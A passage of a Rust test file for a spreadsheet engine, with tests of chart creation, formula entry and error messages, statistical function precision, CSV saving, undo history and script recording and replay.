    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["Mes", "x", "y", "z", "Ventas"], ["Ene", 1, 1, 1, 10], ["Feb", 1, 1, 1, 20], ["Mar", 1, 1, 1, 30], ["Abr", 1, 1, 1, 40]]}),
    )
    .unwrap();

    s.execute("insert.chart", json!({"range": "A1:A5,E1:E5", "type": "pie", "at": "G2"})).unwrap();
    let multi = s.doc().unwrap().wb.active().unwrap().charts.last().unwrap().clone();
    assert_eq!(multi.series.len(), 1);
    assert_eq!(multi.series[0].name.as_deref(), Some("Sheet1!$E$1"));
    assert_eq!(multi.series[0].categories.as_deref(), Some("Sheet1!$A$2:$A$5"));
    assert_eq!(multi.series[0].values, "Sheet1!$E$2:$E$5");

    s.execute("insert.chart", json!({"range": "D1:E5", "type": "pie", "at": "G20"})).unwrap();
    let contiguous = s.doc().unwrap().wb.active().unwrap().charts.last().unwrap().clone();
    assert_eq!(contiguous.series.len(), 2);
    assert_eq!(contiguous.series[0].name.as_deref(), Some("Sheet1!$D$1"));
    assert_eq!(contiguous.series[0].values, "Sheet1!$D$2:$D$5");
    assert_eq!(contiguous.series[1].name.as_deref(), Some("Sheet1!$E$1"));
    assert_eq!(contiguous.series[1].values, "Sheet1!$E$2:$E$5");
}

#[test]
fn chart_category_axis_from_blank_corner_and_select_data() {
    // #287: numeric X values must be the category axis, not a series of their own.
    let mut s = s();
    let series = |s: &Session| -> Vec<(Option<String>, String)> {
        let d = s.doc().unwrap();
        d.wb.active().unwrap().charts.last().unwrap().series.iter().map(|x| (x.categories.clone(), x.values.clone())).collect()
    };
    // A blank top-left cell marks the first column as category labels, numbers or not.
    s.execute("range.setValues", json!({"range": "A1", "values": [[null, "Sales"], [2020, 5], [2021, 7], [2022, 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B4", "type": "line"})).unwrap();
    assert_eq!(series(&s), [(Some("Sheet1!$A$2:$A$4".to_string()), "Sheet1!$B$2:$B$4".to_string())]);

    // With a "Year" header the year column is a series, as before; Select Data fixes it:
    // Horizontal (Category) Axis Labels and Remove on the year series.
    s.execute("range.setValues", json!({"range": "D1", "values": [["Year", "Sales"], [2020, 5], [2021, 7], [2022, 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "D1:E4", "type": "line"})).unwrap();
    assert_eq!(series(&s).len(), 2);
    assert!(s.execute("chart.selectData", json!({})).is_err(), "nothing to change");
    assert!(s.execute("chart.selectData", json!({"categories": "not a range"})).is_err());
    s.execute("chart.selectData", json!({"categories": "=D2:D4", "removeSeries": [0, 7]})).unwrap();
    assert_eq!(series(&s), [(Some("Sheet1!$D$2:$D$4".to_string()), "Sheet1!$E$2:$E$4".to_string())]);
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let data = gridcraft_chart::resolve(&d.wb, d.wb.active_sheet(), sh.charts.last().unwrap());
    assert_eq!(data.categories, ["2020", "2021", "2022"]);
    // The last series can't be removed; "" clears the labels.
    s.execute("chart.selectData", json!({"categories": "", "removeSeries": [0]})).unwrap();
    assert_eq!(series(&s), [(None, "Sheet1!$E$2:$E$4".to_string())]);
}

#[test]
fn entry_and_text_paste_use_inherited_formats_and_cell_overrides() {
    let mut s = s();
    s.execute("home.bold", json!({"range": "B:B", "on": true})).unwrap();
    s.execute("home.formatCells", json!({"range": "3:3", "style": {"num_fmt": "@", "font": {"italic": true}}})).unwrap();
    s.execute("home.fontColor", json!({"range": "B3", "color": "#FF0000"})).unwrap();
    let expected = {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("B3").unwrap())).clone()
    };
    s.execute("cell.set", json!({"cell": "B3", "input": "=1+2"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "00123"})).unwrap();
    s.execute("edit.paste", json!({"at": "D3", "text": "=2+3\t00456"})).unwrap();
    assert_eq!(v(&s, "B3"), Value::text("=1+2"));
    assert_eq!(v(&s, "C3"), Value::text("00123"));
    assert_eq!(v(&s, "D3"), Value::text("=2+3"));
    assert_eq!(v(&s, "E3"), Value::text("00456"));
    s.execute("cell.set", json!({"cell": "B4", "input": "12%"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(d.wb.styles.get(sh.style_id(CellRef::parse("B3").unwrap())), &expected);
    for cell in ["C3", "D3", "E3"] {
        let st = d.wb.styles.get(sh.style_id(CellRef::parse(cell).unwrap()));
        assert!(st.font.italic);
        assert!(!st.font.bold, "row style takes precedence over column style");
        assert_eq!(st.num_fmt.as_str(), "@");
    }
    let percent = d.wb.styles.get(sh.style_id(CellRef::parse("B4").unwrap()));
    assert!(percent.font.bold);
    assert_ne!(percent.num_fmt.as_str(), "General");
}

#[test]
fn enter_values_and_formulas() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "10"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "32"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "=sum(a1:a2"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Number(42.0));
    assert!(s.execute("cell.set", json!({"cell": "A4", "input": "=1+*2"})).is_err());
    s.execute("cell.set", json!({"cell": "B1", "input": "12%"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("B1").unwrap()), "12%");
}

#[test]
fn t_inv_2t_returns_tiny_positive_quantiles_for_two_degrees() {
    let mut s = s();
    // The small expected values come from inverting the two-degree central mass
    // at the exact floating-point inputs. An absolute tolerance would hide the floor.
    for (formula, expected) in [
        ("=T.INV.2T(0.999999999999999,2)", 1.413_083_212_815_397_6e-15),
        ("=T.INV.2T(0.999999999999,2)", 1.414_182_277_536_476_2e-12),
        ("=T.INV.2T(1-2^-53,2)", 1.570_092_458_683_775e-16),
        ("=T.INV.2T(0.999999999999999,2.9)", 1.413_083_212_815_397_6e-15),
        ("=TINV(0.999999999999999,2)", 1.413_083_212_815_397_6e-15),
        ("=T.INV.2T(0.99,2)", 0.014_142_842_783_549_578),
        ("=T.INV.2T(0.5,2)", 0.816_496_580_927_726),
        ("=T.INV.2T(0.05,2)", 4.302_652_729_749_464),
        ("=T.INV.2T(0.05,10)", 2.228_138_851_986_275_3),
    ] {
        s.execute("cell.set", json!({"cell": "A1", "input": formula})).unwrap();
        let Value::Number(actual) = v(&s, "A1") else { panic!("expected a number for {formula}") };
        let relative_error = (actual - expected).abs() / expected;
        assert!(actual > 0.0 && relative_error <= 1e-12, "{formula}: expected {expected}, got {actual}");
    }
    s.execute("cell.set", json!({"cell": "A1", "input": "=T.INV.2T(1,2)"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(0.0));
    for formula in ["=T.INV.2T(0,2)", "=T.INV.2T(-0.1,2)", "=T.INV.2T(1.01,2)", "=T.INV.2T(0.99,0.9)"] {
        s.execute("cell.set", json!({"cell": "A1", "input": formula})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Error(gridcraft_core::CellError::Num), "{formula}");
    }
}

#[test]
fn a_leading_plus_or_minus_starts_a_formula() {
    // #2023: like Excel (and Lotus 1-2-3 before it), typing `+5+4` enters the formula `=+5+4`.
    let mut s = s();
    let input = |s: &Session, a: &str| s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse(a).unwrap()).map(|c| c.input_text());
    for (cell, typed, value) in [
        ("A1", "+5+4", 9.0),
        ("A2", "-5+4", -1.0),
        ("A3", "--5", 5.0),
        ("A4", "-3/4", -0.75),
        ("A5", "+A1*2", 18.0),
        ("A6", "-(A1)", -9.0),
        ("A7", "+1/30", 1.0 / 30.0),
        ("A8", "-1/30", -1.0 / 30.0),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": typed})).unwrap_or_else(|e| panic!("{typed}: {e}"));
        assert_eq!(input(&s, cell), Some(format!("={typed}")), "{typed}");
        assert_eq!(v(&s, cell), Value::Number(value), "{typed}");
    }
    // A signed number is a number, a lone sign is text, and an apostrophe keeps the text.
    for (typed, value) in [
        ("+5", Value::Number(5.0)),
        ("-5", Value::Number(-5.0)),
        ("-12%", Value::Number(-0.12)),
        ("-$5", Value::Number(-5.0)),
        ("-", Value::text("-")),
        ("+", Value::text("+")),
        ("'+5+4", Value::text("+5+4")),
    ] {
        s.execute("cell.set", json!({"cell": "B1", "input": typed})).unwrap();
        assert_eq!(v(&s, "B1"), value, "{typed}");
        assert!(!input(&s, "B1").is_some_and(|t| t.starts_with('=')), "{typed}");
    }
    // Text that would read as a formula is edited with its apostrophe, so confirming the editor
    // unchanged keeps it text; text that wouldn't is edited as it is.
    for (typed, shown) in [
        ("'+5+4", "'+5+4"),
        ("'-5+4", "'-5+4"),
        ("'+1-555-1234", "'+1-555-1234"),
        ("'-abc", "'-abc"),
        ("--", "--"),
        ("+49 170 1234567", "+49 170 1234567"),
        ("+1:30", "+1:30"),
    ] {
        s.execute("cell.set", json!({"cell": "B2", "input": typed})).unwrap();
        let before = v(&s, "B2");
        let edit = {
            let d = s.doc().unwrap();
            crate::display::edit_text(&d.wb, d.wb.active().unwrap(), CellRef::parse("B2").unwrap())
        };
        assert_eq!(edit, shown, "{typed}");
        s.execute("cell.set", json!({"cell": "B2", "input": edit})).unwrap();
        assert_eq!(v(&s, "B2"), before, "{typed} stays text after an unchanged edit");
    }
    // As observed in Excel for the web, an entry that doesn't read as a formula stays text, and
    // one that does but names nothing known is #NAME?. Only `=` entries are refused.
    for typed in ["--", "-----", "+5+", "+49 170 1234567", "+1:30"] {
        s.execute("cell.set", json!({"cell": "C1", "input": typed})).unwrap_or_else(|e| panic!("{typed}: {e}"));
        assert_eq!(v(&s, "C1"), Value::text(typed), "{typed}");
        assert_eq!(input(&s, "C1").as_deref(), Some(typed), "{typed}");
    }
    s.execute("cell.set", json!({"cell": "C2", "input": "- item"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Error(gridcraft_core::CellError::Name));
    // Excel for the web keeps `+1:30` as text (above) but reads `-1:30` as a formula (rows 1 to 30).
    s.execute("cell.set", json!({"cell": "C40", "input": "-1:30"})).unwrap();
    assert_eq!(input(&s, "C40").as_deref(), Some("=-1:30"));
    let e = s.execute("cell.set", json!({"cell": "C1", "input": "=--"})).unwrap_err().to_string();
    assert!(e.contains("problem with this formula"), "{e}");
    assert_eq!(v(&s, "C1"), Value::text("+1:30"), "a refused entry keeps the cell");
    // Pasted or split by Text to Columns, the same rule applies.
    s.execute("edit.paste", json!({"at": "D1", "text": "--\t-5+4\n"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::text("--"));
    assert_eq!(v(&s, "E1"), Value::Number(-1.0));
    s.execute("cell.set", json!({"cell": "F1", "input": "a,--,b"})).unwrap();
    s.execute("data.textToColumns", json!({"range": "F1", "delimiters": [","]})).unwrap();
    assert_eq!([v(&s, "F1"), v(&s, "G1"), v(&s, "H1")], [Value::text("a"), Value::text("--"), Value::text("b")]);
}

#[test]
fn formulas_with_the_wrong_argument_count_are_refused_on_entry() {
    // #363: =DATEDIF(start, end) was stored and showed #VALUE!. Like Excel, entry refuses it and
    // the message gives the signature, so the missing unit argument is visible.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "kept"})).unwrap();
    for (input, word) in [
        ("=DATEDIF(DATE(2024,1,1),DATE(2024,3,15))", "few"),
        ("=1+DATE(2024,1)", "few"),
        ("=SUM()", "few"),
        ("=IFERROR(1,LEFT(\"a\",1,2,3))", "many"),
        ("=datedif(1,2,\"D\",4)", "many"),
    ] {
        let e = s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap_err().to_string();
        assert!(e.contains(&format!("too {word} arguments")), "{input}: {e}");
        assert_eq!(v(&s, "A1"), Value::text("kept"), "{input} must not replace the cell");
    }
    let e = s.execute("cell.set", json!({"cell": "A1", "input": "=DATEDIF(1,2)"})).unwrap_err().to_string();
    assert!(e.contains("DATEDIF(start_date, end_date, unit)"), "{e}");
    // Correct counts, optional arguments left empty, special forms, LAMBDA names and unknown
    // functions (#NAME?) still enter.
    s.execute("formulas.defineName", json!({"name": "TWICE", "refersTo": "=LAMBDA(x,x*2)"})).unwrap();
    for (cell, input) in [
        ("B1", "=DATEDIF(DATE(2024,1,1),DATE(2024,3,15),\"D\")"),
        ("B2", "=IF(TRUE,1)"),
        ("B3", "=LET(a,1,b,2,a+b)"),
        ("B4", "=TWICE(4)"),
        ("B5", "=NOSUCHFUNCTION(1,2,3)"),
        ("B6", "=ROUND(2.5,)"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap_or_else(|e| panic!("{input}: {e}"));
    }
    assert_eq!(v(&s, "B1"), Value::Number(74.0));
    assert_eq!(v(&s, "B4"), Value::Number(8.0));
    // Pasted text that isn't a valid formula stays text, as it does for a parse error.
    s.execute("edit.paste", json!({"at": "C1", "text": "=DATEDIF(1,2)\n"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::text("=DATEDIF(1,2)"));
}

#[test]
fn evaluate_refuses_what_entry_refuses_and_says_why() {
    // `formulas.evaluate` (the CLI's `eval`, MCP's evaluate_formula) gave #NAME? for any formula
    // that didn't parse, which hid the cause: `=SUM(1;2)`, with the `;` a French or German Excel
    // uses, looked like an unknown function.
    let mut s = s();
    let eval = |s: &mut Session, f: &str| s.execute("formulas.evaluate", json!({"formula": f}));
    let e = eval(&mut s, "=SUM(1;2)").unwrap_err().to_string();
    assert!(e.contains("There's a problem with this formula") && e.contains("expected `,`"), "{e}");
    let e = eval(&mut s, "=DATEDIF(1,2)").unwrap_err().to_string();
    assert!(e.contains("too few arguments"), "{e}");
    // What entry accepts evaluates: an unknown function is #NAME?, as in Excel, missing closing
    // parentheses are added, and the `=` is optional.
    assert_eq!(eval(&mut s, "=SOMME(1,2)").unwrap(), json!({"error": "#NAME?"}));
    assert_eq!(eval(&mut s, "=SUM(1,2").unwrap(), json!(3.0));
    assert_eq!(eval(&mut s, "1/4").unwrap(), json!(0.25));
}

#[test]
fn an_incomplete_formula_is_refused_with_an_error_about_what_was_typed() {
    // #2030: `=1+` said "unexpected `)`", although no `)` was typed: entry closes missing
    // parentheses and reported the error of its last retry.
    let mut s = s();
    for (input, msg) in [("=1+", "unexpected end of formula"), ("=SUM(1,+", "unexpected end of formula")] {
        let e = s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap_err().to_string();
        assert!(e.contains("problem with this formula") && e.contains(msg), "{input}: {e}");
        assert!(!e.contains('`'), "{input}: {e}");
    }
    // Missing closing parentheses are still added.
    s.execute("cell.set", json!({"cell": "A1", "input": "=SUM(1,(2+3"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(6.0));
}

#[test]
fn countblank_propagates_a_broken_reference_but_skips_error_cells() {
    let mut s = s();
    for (cell, input) in [
        ("A1", "=#REF!"),
        ("A3", "=\"\""),
        ("A4", "0"),
        ("A5", "name"),
        ("B1", "=COUNTBLANK(#REF!)"),
        ("B2", "=COUNTBLANK(A1)"),
        ("B3", "=COUNTBLANK(A2)"),
        ("B4", "=COUNTBLANK(A1:A5)"),
        ("B5", "=COUNTBLANK(INDIRECT(\"Missing!A1\"))"),
        ("B6", "=COUNTBLANK(INDIRECT(\"A1\"))"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }

    let broken = Value::Error(gridcraft_core::CellError::Ref);
    assert_eq!(v(&s, "A1"), broken, "the valid cell holds a reference error");
    assert_eq!(v(&s, "B1"), broken, "the literal broken reference propagates");
    assert_eq!(v(&s, "B2"), Value::Number(0.0));
    assert_eq!(v(&s, "B3"), Value::Number(1.0));
    assert_eq!(v(&s, "B4"), Value::Number(2.0), "only the actual blank and empty text count");
    assert_eq!(v(&s, "B5"), broken, "an unresolved dynamic reference also propagates");
    assert_eq!(v(&s, "B6"), Value::Number(0.0), "a resolved dynamic reference still skips an error cell");
}

#[test]
fn csv_save_keeps_imported_trailing_fields_until_columns_are_deleted() {
    const SOURCE: &str = "First;Second;\r\nOriginal;keep;\r\n";
    let mut s = s();
    s.execute("file.open", json!({"name": "source.csv", "base64": crate::io::base64_encode(SOURCE.as_bytes())})).unwrap();
    let save = |s: &mut Session, format| {
        let reply = s.execute("file.saveBytes", json!({"format": format})).unwrap();
        String::from_utf8(crate::io::base64_decode(reply["base64"].as_str().unwrap()).unwrap()).unwrap()
    };
    s.execute("cell.set", json!({"cell": "A2", "input": "EDITADO"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;Second;\r\nEDITADO;keep;\r\n");
    assert_eq!(save(&mut s, "tsv"), "First\tSecond\r\nEDITADO\tkeep\r\n");

    s.execute("cell.set", json!({"cell": "D2", "input": "wide"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;Second;;\r\nEDITADO;keep;;wide\r\n");
    s.execute("edit.clearContents", json!({"range": "D2"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;Second;\r\nEDITADO;keep;\r\n");
    s.execute("edit.clearContents", json!({"range": "B2"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;Second;\r\nEDITADO;;\r\n");

    s.execute("home.insertColumns", json!({"cols": "B:B"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;;Second;\r\nEDITADO;;;\r\n");
    s.execute("home.deleteColumns", json!({"cols": "B:B,D:D"})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;Second\r\nEDITADO;\r\n");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(save(&mut s, "csv"), "First;;Second;\r\nEDITADO;;;\r\n");
}

#[test]
fn csv_save_keeps_empty_trailing_fields_when_the_first_value_is_entered() {
    use crate::io::{base64_decode, base64_encode};

    for (source, min_columns, expected) in [(";;\r\n", 3, "x;;\r\n"), ("\r\n", 0, "x\r\n"), ("", 0, "x\r\n")] {
        let mut s = s();
        s.execute("file.open", json!({"name": "source.csv", "base64": base64_encode(source.as_bytes())})).unwrap();
        let sheet = s.doc().unwrap().wb.active().unwrap();
        assert!(sheet.used_range().is_none(), "{source:?}");
        assert_eq!(sheet.csv_min_columns, min_columns, "{source:?}");
        let empty = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
        assert_eq!(empty["bytes"], json!(0), "{source:?}");
        s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
        let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
        assert_eq!(base64_decode(saved["base64"].as_str().unwrap()).unwrap(), expected.as_bytes(), "{source:?}");
    }
}

#[test]
fn undo_redo() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(2.0));
    assert!(s.doc().unwrap().is_dirty());
}

fn sales() -> Session {
    let mut s = Session::new();
    s.execute("file.new", json!({"sample": "sales"})).unwrap();
    s
}

fn undo_depth(s: &Session) -> usize {
    s.doc().unwrap().undo.len()
}

fn workbook(s: &Session) -> gridcraft_model::Workbook {
    (*s.doc().unwrap().wb).clone()
}

#[test]
fn subtotal_is_one_undo_step() {
    // Each row insert, label, formula, bold and group Subtotal ran was its own undo step (9, then
    // 19), and the second Ctrl+Z jumped to a half-built Subtotal.
    let mut s = sales();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    assert_eq!(undo_depth(&s), 1);
    let start = workbook(&s);
    s.execute("data.subtotal", json!({"columns": ["J"], "function": "average", "groupBy": "A", "header": "x"})).unwrap();
    assert_eq!(undo_depth(&s), 2);
    let once = workbook(&s);
    assert_ne!(once, start);
    s.execute("data.subtotal", json!({})).unwrap();
    assert_eq!(undo_depth(&s), 3);
    assert_eq!(s.doc().unwrap().undo.last().unwrap().label, "Subtotal");
    let twice = workbook(&s);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(workbook(&s), once);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(workbook(&s), start);
    s.execute("edit.redo", json!({"steps": 2})).unwrap();
    assert_eq!(workbook(&s), twice);
}

#[test]
fn subtotal_near_the_history_limit_keeps_the_oldest_steps() {
    // The nested steps used to trim the 100-step history before they were taken back, so undoing
    // everything no longer reached the starting workbook.
    let mut s = sales();
    let start = workbook(&s);
    for i in 0..99 {
        s.execute("cell.set", json!({"cell": "N1", "input": i.to_string()})).unwrap();
    }
    let before = undo_depth(&s);
    s.execute("data.subtotal", json!({"columns": ["J"], "groupBy": "A"})).unwrap();
    assert_eq!(undo_depth(&s), before + 1, "Subtotal adds one step and the history drops none");
    s.execute("edit.undo", json!({"steps": 100})).unwrap();
    assert_eq!(workbook(&s), start);
}

#[test]
fn commands_that_run_other_commands_are_one_undo_step() {
    let mut s = Session::new();
    s.new_workbook();
    s.execute("range.setValues", json!({"range": "A1", "values": [["H"], ["a"], ["a"], ["b"]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A4", "header": true})).unwrap();
    let depth = undo_depth(&s);
    let start = workbook(&s);
    s.execute("table.removeDuplicates", json!({})).unwrap();
    assert_ne!(workbook(&s), start);
    assert_eq!(undo_depth(&s), depth + 1);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(workbook(&s), start);
}

#[test]
fn a_script_is_one_undo_step_and_its_own_undo_takes_back_its_own_step() {
    let mut s = Session::new();
    s.new_workbook();
    s.execute("cell.set", json!({"cell": "C1", "input": "before"})).unwrap();
    let cmds = json!([
        {"command": "cell.set", "params": {"cell": "A1", "input": "1"}},
        {"command": "edit.undo", "params": {}},
        {"command": "cell.set", "params": {"cell": "B1", "input": "2"}},
    ]);
    s.execute("automate.newScript", json!({"name": "S", "commands": cmds})).unwrap();
    let depth = undo_depth(&s);
    let start = workbook(&s);
    s.execute("automate.runScript", json!({"name": "S"})).unwrap();
    // The script's Undo took back its own A1, not C1 from before the script.
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_eq!(v(&s, "B1"), Value::Number(2.0));
    assert_eq!(v(&s, "C1"), Value::Text("before".into()));
    assert_eq!(undo_depth(&s), depth + 1);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(workbook(&s), start);
}

#[test]
fn undo_after_a_script_replays_as_one_journal_step() {
    fn with_script() -> Session {
        let mut s = Session::new();
        s.new_workbook();
        s.execute(
            "automate.newScript",
            json!({"name": "S", "commands": [
                {"command": "cell.set", "params": {"cell": "A1", "input": "1"}},
                {"command": "cell.set", "params": {"cell": "B1", "input": "2"}}
            ]}),
        )
        .unwrap();
        s
    }

    let mut s = with_script();
    let journal_at = s.journal.len();
    s.execute("automate.runScript", json!({"name": "S"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_eq!(v(&s, "B1"), Value::Empty);
    assert_eq!(s.journal[journal_at].0, "automate.runScript");
    assert_eq!(s.journal[journal_at].1["commands"].as_array().map(Vec::len), Some(2));
    assert_eq!(s.journal.get(journal_at + 1).map(|entry| entry.0.as_str()), Some("edit.undo"));

    // The journal carries the steps, so replay does not depend on the saved script still existing.
    let mut replay = with_script();
    replay.execute("automate.deleteScript", json!({"name": "S"})).unwrap();
    replay.journal.clear();
    for (id, params) in &s.journal[journal_at..] {
        replay.execute(id, params.clone()).unwrap_or_else(|e| panic!("{id}: {e}"));
    }
    assert_eq!(v(&replay, "A1"), Value::Empty);
    assert_eq!(v(&replay, "B1"), Value::Empty);
}

/// Records `act` as a script, then checks the recording and the journal hold `expect` (each step
/// once, none of the commands a step ran for itself) and that both replay `act` on a fresh copy.
/// `act` must add `undo_steps` undo steps.
fn record_and_replay(fresh: fn() -> Session, act: impl Fn(&mut Session), expect: &[&str], undo_steps: usize) {
    let mut s = fresh();
    let journal_at = s.journal.len();
    s.execute("automate.recordActions", json!({})).unwrap();
    let depth = undo_depth(&s);
    act(&mut s);
    // Each recorded action is still the one undo step it is on its own.
    assert_eq!(undo_depth(&s), depth + undo_steps);
    let r = s.execute("automate.recordActions", json!({"stop": true, "name": "Rec"})).unwrap();
    let mut ids = Vec::new();
    for (id, params) in &s.journal[journal_at..] {
        if id == "automate.runScript" {
            ids.extend(params["commands"].as_array().into_iter().flatten().filter_map(|step| step["command"].as_str().map(str::to_string)));
        } else if !id.starts_with("automate.") {
            ids.push(id.clone());
        }
    }
    assert_eq!(ids, expect.iter().map(|id| (*id).to_string()).collect::<Vec<_>>(), "journal");
    assert_eq!(r["steps"], expect.len());
    let sheets = s.doc().unwrap().wb.sheets.clone();

    // Replaying the journal on a fresh copy gives the same sheets...
    let mut j = fresh();
    for (id, p) in s.journal[journal_at..].iter().filter(|(id, _)| !id.starts_with("automate.") || id == "automate.runScript") {
        j.execute(id, p.clone()).unwrap_or_else(|e| panic!("{id}: {e}"));
    }
    assert!(j.doc().unwrap().wb.sheets == sheets, "journal replay differs");
    // ...and so does running the recorded script there.
    let mut steps = Vec::new();
    for (id, params) in &s.journal[journal_at..] {
        if id == "automate.runScript" {
            steps.extend(params["commands"].as_array().into_iter().flatten().cloned());
        } else if !id.starts_with("automate.") {
            steps.push(json!({"command": id, "params": params}));
        }
    }
    let mut r = fresh();
    r.execute("automate.newScript", json!({"name": "Rec", "commands": steps})).unwrap();
    r.execute("automate.runScript", json!({"name": "Rec"})).unwrap();
    assert!(r.doc().unwrap().wb.sheets == sheets, "script replay differs");
}

#[test]
fn a_recorded_subtotal_replays_once() {
    // The rows, labels, formulas, bold and groups Subtotal ran were journaled ahead of it, so a
    // recording replayed them and then ran Subtotal again on top.
    record_and_replay(
        sales,
        |s| {
            s.execute("data.subtotal", json!({"columns": ["J"], "groupBy": "A"})).unwrap();
        },
        &["data.subtotal"],
        1,
    );
}

#[test]
fn a_recorded_run_script_replays_its_steps_once() {
    // Run Script is journaled as one entry that carries its steps (not once for each step), so
    // the recording replays on a copy that doesn't have the script.
    fn with_script() -> Session {
        let mut s = sales();
        let cmds = json!([
            {"command": "cell.set", "params": {"cell": "N1", "input": "total"}},
            {"command": "data.subtotal", "params": {"columns": ["J"], "groupBy": "A"}},
        ]);
        s.execute("automate.newScript", json!({"name": "Sub", "commands": cmds})).unwrap();
        s
    }
    record_and_replay(
        with_script,
        |s| {
            s.execute("automate.runScript", json!({"name": "Sub"})).unwrap();
            s.execute("cell.set", json!({"cell": "N2", "input": "after"})).unwrap();
        },
        &["cell.set", "data.subtotal", "cell.set"],
        2,
    );
    let mut s = with_script();
    let depth = undo_depth(&s);
    s.execute("automate.runScript", json!({"name": "Sub"})).unwrap();
    assert_eq!(undo_depth(&s), depth + 1, "a script is one undo step");
    let journaled_run = s.journal.iter().find(|(id, _)| id == "automate.runScript").map(|(_, params)| &params["commands"]);
    assert!(journaled_run.is_some_and(|commands| commands.as_array().is_some_and(|commands| !commands.is_empty())));
}

#[test]
fn a_command_that_runs_other_commands_is_journaled_once() {
    // From Text/CSV runs Insert Sheet, Set Values, Insert Table and AutoFit.
    fn book() -> Session {
        let mut s = Session::new();
        s.new_workbook();
        s
    }
    record_and_replay(
        book,
        |s| {
            s.execute("data.fromTextCsv", json!({"text": "Name,Qty\na,1\na,1\nb,2", "sheet": "Imported"})).unwrap();
            s.execute("table.removeDuplicates", json!({})).unwrap();
        },
        &["data.fromTextCsv", "table.removeDuplicates"],
        2,
    );
}

#[test]
fn a_failed_nested_step_leaves_the_journal_working() {
    // A script whose step fails must not leave the journal switched off.
    let mut s = sales();
    let _ = s.execute("automate.runScript", json!({"name": "missing"}));
    s.execute("automate.newScript", json!({"name": "Bad", "commands": [{"command": "cell.set", "params": {}}]})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "Bad"})).is_err());
    let at = s.journal.len();
    s.execute("cell.set", json!({"cell": "N1", "input": "1"})).unwrap();
    assert_eq!(s.journal.len(), at + 1);
}

#[test]
fn functions_entered_by_script_steps_reach_recently_used() {
    let mut s = sales();
    s.execute("automate.newScript", json!({"name": "Len", "commands": [{"command": "cell.set", "params": {"cell": "N1", "input": "=LEN(\"a\")"}}]}))
        .unwrap();
    s.execute("automate.runScript", json!({"name": "Len"})).unwrap();
    assert_eq!(s.prefs.recent_functions.first().map(String::as_str), Some("LEN"));
}

#[test]
fn a_failed_script_changes_nothing_and_journals_nothing() {
    let mut s = sales();
    let start = workbook(&s);
    let (depth, journal) = (undo_depth(&s), s.journal.len());
    let steps = json!([
        {"command": "cell.set", "params": {"cell": "N1", "input": "ok"}},
        {"command": "cell.set", "params": {}},
        {"command": "cell.set", "params": {"cell": "N3", "input": "ok"}},
    ]);
    assert!(s.execute("automate.runScript", json!({"commands": steps})).is_err());
    assert_eq!(workbook(&s), start);
    assert_eq!(undo_depth(&s), depth);
    assert_eq!(s.journal.len(), journal);
    // The journal still works afterwards.
    s.execute("cell.set", json!({"cell": "N1", "input": "1"})).unwrap();
    assert_eq!(s.journal.len(), journal + 1);
}

#[test]
fn a_failed_script_leaves_a_clean_workbook_clean_after_a_view_step() {
    let mut s = sales();
    {
        let d = s.doc_mut().unwrap();
        d.saved = d.wb.clone();
    }
    assert!(!s.doc().unwrap().is_dirty());
    let steps = json!([
        {"command": "view.zoom", "params": {"percent": 120}},
        {"command": "cell.set", "params": {}},
    ]);
    assert!(s.execute("automate.runScript", json!({"commands": steps})).is_err());
    assert!(!s.doc().unwrap().is_dirty());
}

#[test]
fn a_journaled_script_run_is_refused_in_a_workbook_whose_scripts_are_not_trusted() {
    let mut s = opened_with_script();
    s.execute("automate.trustScripts", json!({})).unwrap();
    s.execute("automate.runScript", json!({"name": "Fill"})).unwrap();
